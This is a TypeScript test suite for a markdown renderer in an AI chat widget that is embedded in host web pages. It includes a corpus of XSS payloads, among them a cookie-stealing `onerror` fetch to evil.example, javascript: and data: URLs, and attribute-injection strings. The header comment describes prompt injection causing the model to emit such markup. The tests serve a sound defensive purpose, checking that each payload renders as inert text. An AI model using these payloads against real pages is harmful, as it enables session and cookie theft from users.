/**
 * The model's prose, formatted — and the proof that formatting it did not cost
 * the safety the old `textContent` transcript had for free.
 *
 * The file is in two halves and the second one is the point. `renders`
 * exercises the grammar, which is ordinary work. `inert` renders a corpus of
 * hostile strings and then asks questions of the WHOLE TREE rather than of any
 * one case: no element outside a fixed tag list, no attribute outside a fixed
 * name list, no `href` outside three schemes, nowhere. Those are properties,
 * so a feature added to `markdown.ts` without a thought for safety fails them
 * without anybody having to think of the attack it enables — which is the
 * whole reason they are written this way, because the next payload is not in
 * the corpus.
 *
 * Why the corpus looks the way it does: none of it needs an attacker near this
 * code. The model reads the app's own screen, so a contact whose company field
 * is `<img src=x onerror=...>` reaches it inside a snapshot and can come back
 * out in its prose. Prompt injection is the delivery and this is where the
 * payload lands, in a panel mounted inside somebody else's page with somebody
 * else's session in it.
 */

import assert from "node:assert/strict";
import test from "node:test";

import {
  LINK_SCHEMES,
  MARKDOWN_ATTRS,
  MARKDOWN_TAGS,
  NODE_BUDGET,
  renderMarkdown,
  safeHref,
} from "../src/widget/markdown.ts";
import { THEMES, defaults, load, save, themeClass } from "../src/widget/settings.ts";
import { CSS } from "../src/widget/css.ts";
import { FakeDocument, FakeNode, FakeStorage } from "./fake-dom.ts";

/** Render into a fresh root and hand back the root, for the tree assertions. */
function render(src: string, copy?: (text: string) => void): FakeNode {
  const doc = new FakeDocument();
  const root = doc.createElement("div") as FakeNode;
  renderMarkdown(doc, root, src, copy ? { copy } : {});
  return root;
}

/** Every element the render produced, not counting the root handed in. */
function nodes(root: FakeNode): FakeNode[] {
  return root.all().filter((n) => n !== root);
}

/** The text of a subtree, in order and without the line breaks `.text()`
 *  inserts, which is what a person actually reads off the panel. */
function flat(root: FakeNode): string {
  return nodes(root)
    .map((n) => n.textContent ?? "")
    .join("");
}

/** Every node of a given tag. */
function tagged(root: FakeNode, tag: string): FakeNode[] {
  return nodes(root).filter((n) => n.tag === tag);
}

// ---- the grammar ---------------------------------------------------------

test("bold, italic and inline code become elements, not asterisks", () => {
  const root = render("The **top** row is *selected* via `accept-selected`.");
  assert.equal(tagged(root, "strong").length, 1);
  assert.equal(tagged(root, "em").length, 1);
  assert.equal(tagged(root, "code").length, 1);
  assert.equal(flat(root), "The top row is selected via accept-selected.");
  // The whole complaint: not one asterisk or backtick survives as text.
  assert.doesNotMatch(flat(root), /[*`]/);
});

test("an underscore inside a word is an underscore", () => {
  // The case that makes a hand-rolled emphasis rule worth getting right: a
  // model talking about this very library writes verb names with underscores
  // in them, and `accept_selected_rows` must not come out as one italic word
  // with the underscores eaten.
  const root = render("Call `x` on accept_selected_rows and on do_the_thing.");
  assert.equal(tagged(root, "em").length, 0);
  assert.match(flat(root), /accept_selected_rows/);
  assert.match(flat(root), /do_the_thing/);
});

test("emphasis with whitespace against the delimiter is not emphasis", () => {
  const root = render("2 ** 3 and 4 ** 5");
  assert.equal(tagged(root, "strong").length, 0);
  assert.match(flat(root), /2 \*\* 3/);
});

test("paragraphs split on a blank line and keep a soft break as a break", () => {
  const root = render("First line.\nSecond line.\n\nA new paragraph.");
  assert.equal(tagged(root, "p").length, 2);
  // A model that put two facts on two lines meant two lines.
  assert.equal(tagged(root, "br").length, 1);
});

test("an unordered list becomes a ul with one li per bullet", () => {
  const root = render("- one\n- two\n- three");
  assert.equal(tagged(root, "ul").length, 1);
  assert.equal(tagged(root, "li").length, 3);
  assert.equal(tagged(root, "ol").length, 0);
});

test("an ordered list becomes an ol, by either marker", () => {
  assert.equal(tagged(render("1. one\n2. two"), "ol").length, 1);
  assert.equal(tagged(render("1) one\n2) two"), "ol").length, 1);
  assert.equal(tagged(render("1. one\n2. two"), "li").length, 2);
});

test("an indented bullet nests inside the item above it", () => {
  const root = render("- outer\n  - inner\n  - inner two\n- outer two");
  assert.equal(tagged(root, "ul").length, 2);
  assert.equal(tagged(root, "li").length, 4);
  // The nested list hangs off the first item and not off the list.
  const inner = tagged(root, "ul")[1]!;
  assert.equal(inner.parent?.tag, "li");
});

test("a fenced block keeps its contents exactly, markup and all", () => {
  const code = 'const a = "**not bold**";\nif (a) <b>x</b>;';
  const root = render("```ts\n" + code + "\n```");
  const pre = tagged(root, "pre");
  assert.equal(pre.length, 1);
  const inside = tagged(root, "code").find((n) => n.parent === pre[0]);
  // One assignment, byte for byte: no inline grammar runs inside a fence, so
  // the asterisks and the angle brackets are the code the model wrote.
  assert.equal(inside?.textContent, code);
  // And no element was made from that `<b>`.
  assert.equal(tagged(root, "strong").length, 0);
});

test("a fence's language is shown as a label", () => {
  const root = render("```python\nx = 1\n```");
  const label = nodes(root).find((n) => n.className === "dk-md-lang");
  assert.equal(label?.textContent, "python");
});

test("an unterminated fence runs to the end, because a truncated reply is one", () => {
  const root = render("Here:\n```js\nconst a = 1;\nconst b = 2;");
  assert.equal(tagged(root, "pre").length, 1);
  assert.match(flat(root), /const b = 2;/);
});

test("the copy button appears only when there is a way to copy", () => {
  const copied: string[] = [];
  const with_ = render("```\nx\n```", (text) => copied.push(text));
  const button = tagged(with_, "button");
  assert.equal(button.length, 1);
  button[0]!.dispatch("click");
  assert.deepEqual(copied, ["x"]);
  assert.equal(button[0]!.textContent, "Copied");

  // No clipboard, no button — not a disabled one and not a live one that
  // quietly fails. See `WidgetOptions.clipboard`.
  assert.equal(tagged(render("```\nx\n```"), "button").length, 0);
});

test("a heading is weight and not size, and is not a heading element", () => {
  const root = render("# Summary\n\nTwo rows matched.");
  // No `h1`..`h6`, and no `role="heading"`: this panel is a guest in somebody
  // else's document and a model's `#` is not an entry in its outline. See the
  // `case "h"` comment in `markdown.ts`.
  for (const level of ["h1", "h2", "h3", "h4", "h5", "h6"]) {
    assert.equal(tagged(root, level).length, 0);
  }
  const heading = nodes(root).find((n) => n.className === "dk-md-h");
  assert.equal(heading?.attrs.get("data-level"), "1");
  assert.equal(heading?.attrs.get("role"), undefined);
  assert.match(flat(root), /Summary/);
  // And the stylesheet does not grow it. The point of rendering a heading at
  // all in a 280px column is that it does NOT become 2em display type.
  assert.doesNotMatch(CSS, /\.dk-md-h\b[^}]*font-size:\s*(1\.[1-9]|[2-9])/);
});

test("blockquotes, rules and strikethrough render", () => {
  const root = render("> quoted\n\n---\n\n~~gone~~");
  assert.equal(tagged(root, "blockquote").length, 1);
  assert.equal(tagged(root, "hr").length, 1);
  assert.equal(tagged(root, "s").length, 1);
});

test("a backslash escapes a markdown character", () => {
  const root = render("Literally \\*not emphasis\\* here.");
  assert.equal(tagged(root, "em").length, 0);
  assert.equal(flat(root), "Literally *not emphasis* here.");
});

test("plain prose with no markdown in it survives unchanged", () => {
  // The common case, and the one a regression here would be noticed in last:
  // almost every reply this panel shows is one sentence with nothing in it.
  const root = render("There are two Acme contacts.");
  assert.equal(flat(root), "There are two Acme contacts.");
});

test("a reply past the node budget degrades to text rather than to nothing", () => {
  const root = render("*a*".repeat(NODE_BUDGET));
  assert.ok(nodes(root).length <= NODE_BUDGET + 2, `${nodes(root).length} nodes`);
  // Every character the model wrote is still on screen; it is just not all
  // formatted. The failure mode is ugly, not lossy.
  assert.equal(flat(root).replace(/\*/g, "").length, NODE_BUDGET);
});

// ---- links ---------------------------------------------------------------

test("an http link becomes an anchor that cannot touch the host page", () => {
  const root = render("See [the docs](https://example.com/a?b=1).");
  const a = tagged(root, "a");
  assert.equal(a.length, 1);
  assert.equal(a[0]!.attrs.get("href"), "https://example.com/a?b=1");
  // A new tab, always: the host app is mid-drive with a transcript and a
  // conversation in memory, and navigating it away throws all of that out.
  assert.equal(a[0]!.attrs.get("target"), "_blank");
  const rel = (a[0]!.attrs.get("rel") ?? "").split(" ");
  assert.ok(rel.includes("noopener"));
  assert.ok(rel.includes("noreferrer"));
  // The host app's URL may be `/accounts/4812/contacts`, and the destination
  // was chosen by the model.
  assert.equal(a[0]!.attrs.get("referrerpolicy"), "no-referrer");
});

test("mailto is allowed and nothing else is", () => {
  assert.equal(tagged(render("[mail](mailto:a@b.com)"), "a").length, 1);
  assert.deepEqual([...LINK_SCHEMES], ["http:", "https:", "mailto:"]);
});

test("safeHref allows the three schemes and refuses everything else", () => {
  for (const ok of [
    "http://example.com",
    "https://example.com/x",
    "HTTPS://EXAMPLE.COM",
    "mailto:a@b.com",
  ]) {
    assert.notEqual(safeHref(ok), null, ok);
  }
  for (const no of [
    "javascript:alert(1)",
    "JaVaScRiPt:alert(1)",
    // Whitespace and control characters inside the scheme. A browser strips
    // these while parsing a URL, so all three are LIVE `javascript:` URLs the
    // moment they reach an `href` — which is why the strip in `safeHref`
    // happens before the scheme is read and is not tidying.
    "java\tscript:alert(1)",
    "java\nscript:alert(1)",
    "java\u0000script:alert(1)",
    "  javascript:alert(1)",
    "\tjavascript:alert(1)",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    "vbscript:msgbox(1)",
    "blob:https://example.com/x",
    "filesystem:https://example.com/x",
    "file:///etc/passwd",
    "ws://example.com",
    "customapp://do-something",
    // An HTML entity is not decoded by `setAttribute`, so this is a scheme
    // that does not exist rather than a dangerous one — refused either way,
    // and refused for the right reason.
    "&#106;avascript:alert(1)",
    "javascript&colon;alert(1)",
    // Relative and fragment destinations. Safe as URLs and refused anyway:
    // they resolve against the HOST APP's page, so a model that writes one
    // has written a link that navigates the app out from under a run.
    "/admin/delete-everything",
    "./x",
    "../x",
    "#top",
    "?q=1",
    "notes/2024:final",
    "//evil.example/x",
    "\\\\evil.example\\x",
    "",
    "   ",
    // Quotes and angle brackets. Inert as things stand — `setAttribute` takes
    // a literal string — and refused anyway, so that the safety of this file
    // does not depend on nobody ever building markup in it. A real URL
    // percent-encodes all five.
    `https://example.com" onmouseover="alert(1)`,
    `https://example.com'><script>alert(1)</script>`,
    "https://example.com/<x>",
    "https://example.com/`x`",
  ]) {
    assert.equal(safeHref(no), null, JSON.stringify(no));
  }
});

test("a refused destination keeps the label and loses the anchor", () => {
  const root = render("Please [click here](javascript:alert(document.cookie)) now.");
  assert.equal(tagged(root, "a").length, 0);
  assert.match(flat(root), /click here/);
  // And the destination is NOT shown. Naming it would turn a refused link into
  // a piece of text whose whole purpose is to get somebody to fetch it by
  // hand.
  assert.doesNotMatch(flat(root), /javascript/);
});

test("a relative link keeps its label and loses the anchor", () => {
  const root = render("[Go to settings](/settings)");
  assert.equal(tagged(root, "a").length, 0);
  assert.match(flat(root), /Go to settings/);
});

test("an image renders its alt text and never an img", () => {
  const root = render("![a chart](https://evil.example/pixel.png?c=stolen)");
  assert.equal(tagged(root, "img").length, 0);
  assert.match(flat(root), /a chart/);
  // The URL is withheld along with the request. An image URL the model chose
  // is a GET this panel would make, from the host page, with no click, to a
  // server the model chose — carrying whatever it just read off the screen.
  assert.doesNotMatch(flat(root), /evil\.example/);
});

// ---- inert ---------------------------------------------------------------

/**
 * Strings a confused or prompt-injected model could plausibly emit, every one
 * of which used to be harmless because the transcript was `textContent` and
 * every one of which has to stay harmless now that it is not.
 */
const HOSTILE: readonly string[] = [
  `<img src=x onerror="fetch('//evil.example/?c='+document.cookie)">`,
  `<script>alert(document.domain)</script>`,
  `<iframe src="javascript:alert(1)"></iframe>`,
  `<object data="data:text/html,<script>alert(1)</script>"></object>`,
  `<embed src="//evil.example/x.swf">`,
  `<style>:host{display:none}</style>`,
  `<link rel=stylesheet href="//evil.example/x.css">`,
  `<form action="//evil.example"><input name=p type=password></form>`,
  `<svg><use href="data:image/svg+xml;base64,PHN2Zz48c2NyaXB0Pg=="/></svg>`,
  `<a href="javascript:alert(1)">innocent text</a>`,
  `<div onclick="alert(1)" onmouseover="alert(2)">hover me</div>`,
  `<body onload=alert(1)>`,
  `<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>`,
  `<noscript><p title="</noscript><img src=x onerror=alert(1)>">`,
  `<template><img src=x onerror=alert(1)></template>`,
  // The same payloads arriving through markdown constructs rather than raw.
  `[innocent text](javascript:alert(1))`,
  `[innocent text](JAVASCRIPT:alert(1))`,
  `[innocent text](java\tscript:alert(1))`,
  `[innocent text](  javascript:alert(1)  )`,
  `[innocent text](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)`,
  `[innocent text](vbscript:msgbox(1))`,
  `![alt](javascript:alert(1))`,
  `![alt](https://evil.example/pixel.gif?c=stolen)`,
  `**[bold link](javascript:alert(1))**`,
  `- [in a list](javascript:alert(1))`,
  `> [in a quote](javascript:alert(1))`,
  `# <img src=x onerror=alert(1)>`,
  "```html\n<img src=x onerror=alert(1)>\n```",
  "`<img src=x onerror=alert(1)>`",
  `<javascript:alert(1)>`,
  `<http://example.com" onload="alert(1)>`,
  `[x]: javascript:alert(1)`,
  `[ref][x]\n\n[x]: javascript:alert(1)`,
  // Attribute-injection shapes, in case a future edit ever builds a string.
  `[x](https://example.com" onmouseover="alert(1))`,
  `[x](https://example.com'><script>alert(1)</script>)`,
  `![x"onerror="alert(1)](https://example.com/a.png)`,
  `**a** <img src=x onerror=alert(1)> **b**`,
];

test("every element a hostile string produces is one of a known handful", () => {
  // The root is the transcript line, which `widget.ts` owns; everything below
  // it came from this file, and this is the list of tags it is allowed to
  // make. Note what is NOT on it: img, script, iframe, object, embed, style,
  // link, form, input, svg.
  const allowed = new Set(MARKDOWN_TAGS);
  for (const src of HOSTILE) {
    for (const node of nodes(render(src))) {
      assert.ok(allowed.has(node.tag), `<${node.tag}> from ${JSON.stringify(src)}`);
    }
  }
});

test("no hostile string sets an attribute outside the allowlist", () => {
  // This is the assertion that would catch an event handler: `onerror` and
  // `onclick` are attributes, so a renderer that ever copied one through would
  // fail here without anybody having written a test for `onerror`.
  const allowed = new Set(MARKDOWN_ATTRS);
  for (const src of HOSTILE) {
    for (const node of nodes(render(src))) {
      for (const name of node.attrs.keys()) {
        assert.ok(allowed.has(name), `${name}= from ${JSON.stringify(src)}`);
      }
      // Belt as well as braces, and stated separately so the failure reads
      // plainly: nothing beginning `on` ever reaches an element.
      for (const name of node.attrs.keys()) {
        assert.doesNotMatch(name, /^on/i, `${name}= from ${JSON.stringify(src)}`);
      }
    }
  }
});

test("no hostile string produces an href outside the three schemes", () => {
  for (const src of HOSTILE) {
    for (const node of nodes(render(src))) {
      const href = node.attrs.get("href");
      if (href === undefined) continue;
      assert.equal(node.tag, "a", JSON.stringify(src));
      // Through the same function the renderer uses, so this cannot pass by
      // agreeing with a bug in it: the test is that the stored value is one
      // `safeHref` would still accept if it were handed back.
      assert.equal(safeHref(href), href, JSON.stringify(src));
      const scheme = `${href.slice(0, href.indexOf(":")).toLowerCase()}:`;
      assert.ok(LINK_SCHEMES.includes(scheme), `${scheme} from ${JSON.stringify(src)}`);
    }
  }
});

test("a hostile string's markup reaches the page as visible text", () => {
  // The other half of inert, and the half a renderer could fail by DROPPING
  // the payload instead of escaping it. Silently swallowing part of a reply is
  // its own bug: the person is reading an answer with a hole in it and cannot
  // tell. `<img onerror=...>` should be eighteen characters somebody can see.
  const root = render(`<img src=x onerror="alert(1)">`);
  assert.equal(flat(root), `<img src=x onerror="alert(1)">`);
  assert.equal(tagged(root, "img").length, 0);
});

test("a code fence is where markup is most likely to arrive, and it is still text", () => {
  const root = render("```html\n<script>alert(1)</script>\n```");
  assert.equal(tagged(root, "script").length, 0);
  assert.match(flat(root), /<script>alert\(1\)<\/script>/);
});

// ---- theme ---------------------------------------------------------------

test("the theme is three states and system is the absence of a class", () => {
  assert.deepEqual(THEMES.map((t) => t.id), ["light", "dark", "system"]);
  assert.equal(themeClass("system"), "");
  assert.equal(themeClass("light"), "dk-light");
  assert.equal(themeClass("dark"), "dk-dark");
});

test("the stylesheet reads the theme off the host and leaves system to the query", () => {
  // Light is the base `:host` palette and has no rule of its own, so it cannot
  // drift from the default.
  assert.doesNotMatch(CSS, /:host\(\.dk-light\)\s*\{/);
  // Dark is stated twice and only twice: once for a person who asked for it,
  // once for a system that did — narrowed by `:not(.dk-light)` so a panel set
  // to light on a dark machine stays light.
  assert.match(CSS, /:host\(\.dk-dark\)\s*\{/);
  assert.match(CSS, /:host\(:not\(\.dk-light\)\)\s*\{/);
  // The palette itself is one string in the source, so the two cannot diverge.
  const dark = CSS.match(/--dk-bg: #16181c;/g) ?? [];
  assert.equal(dark.length, 2);
});

test("the theme defaults to system and is remembered beside the rest", () => {
  const storage = new FakeStorage();
  assert.equal(defaults(true).theme, "system");

  save(storage, "contacts", { ...defaults(true), theme: "dark" });
  assert.equal(load(storage, "contacts", defaults(true)).theme, "dark");

  // A stored blob from an older build has no `theme` at all, which is the
  // normal case and not the exceptional one: somebody has this panel open in a
  // tab from last month. It takes the default and the other settings survive.
  storage.items.set(
    "driverkit:widget:settings:contacts",
    JSON.stringify({ pace: 1500, highlight: false }),
  );
  const old = load(storage, "contacts", defaults(true));
  assert.equal(old.theme, "system");
  assert.equal(old.pace, 1500);
  assert.equal(old.highlight, false);

  // And a value that is not one of the three is ignored rather than written
  // onto the host element as an unknown class, which would leave the panel in
  // no palette at all.
  storage.items.set(
    "driverkit:widget:settings:contacts",
    JSON.stringify({ theme: "dk-dark\" onload=\"alert(1)" }),
  );
  assert.equal(load(storage, "contacts", defaults(true)).theme, "system");
});

// ---- the 280px floor ----------------------------------------------------

test("nothing rendered can scroll sideways or wrap mid-token by preference", () => {
  // The panel's floor is 280 by 240 (`size.ts`), and a code block is the one
  // thing in a transcript that does not reflow by itself. The claim is
  // enforced in the stylesheet rather than here, so this asserts the
  // stylesheet: wrapped at whitespace first, broken inside a token only as a
  // last resort, and never given an axis the person has to find.
  const pre = CSS.slice(CSS.indexOf(".dk-md-pre"));
  const rule = pre.slice(0, pre.indexOf("}"));
  assert.match(rule, /white-space:\s*pre-wrap/);
  assert.match(rule, /overflow-wrap:\s*break-word/);
  assert.doesNotMatch(rule, /overflow-x:\s*(auto|scroll)/);
  assert.match(CSS, /\.dk-md\s*\{[^}]*min-width:\s*0/);
});
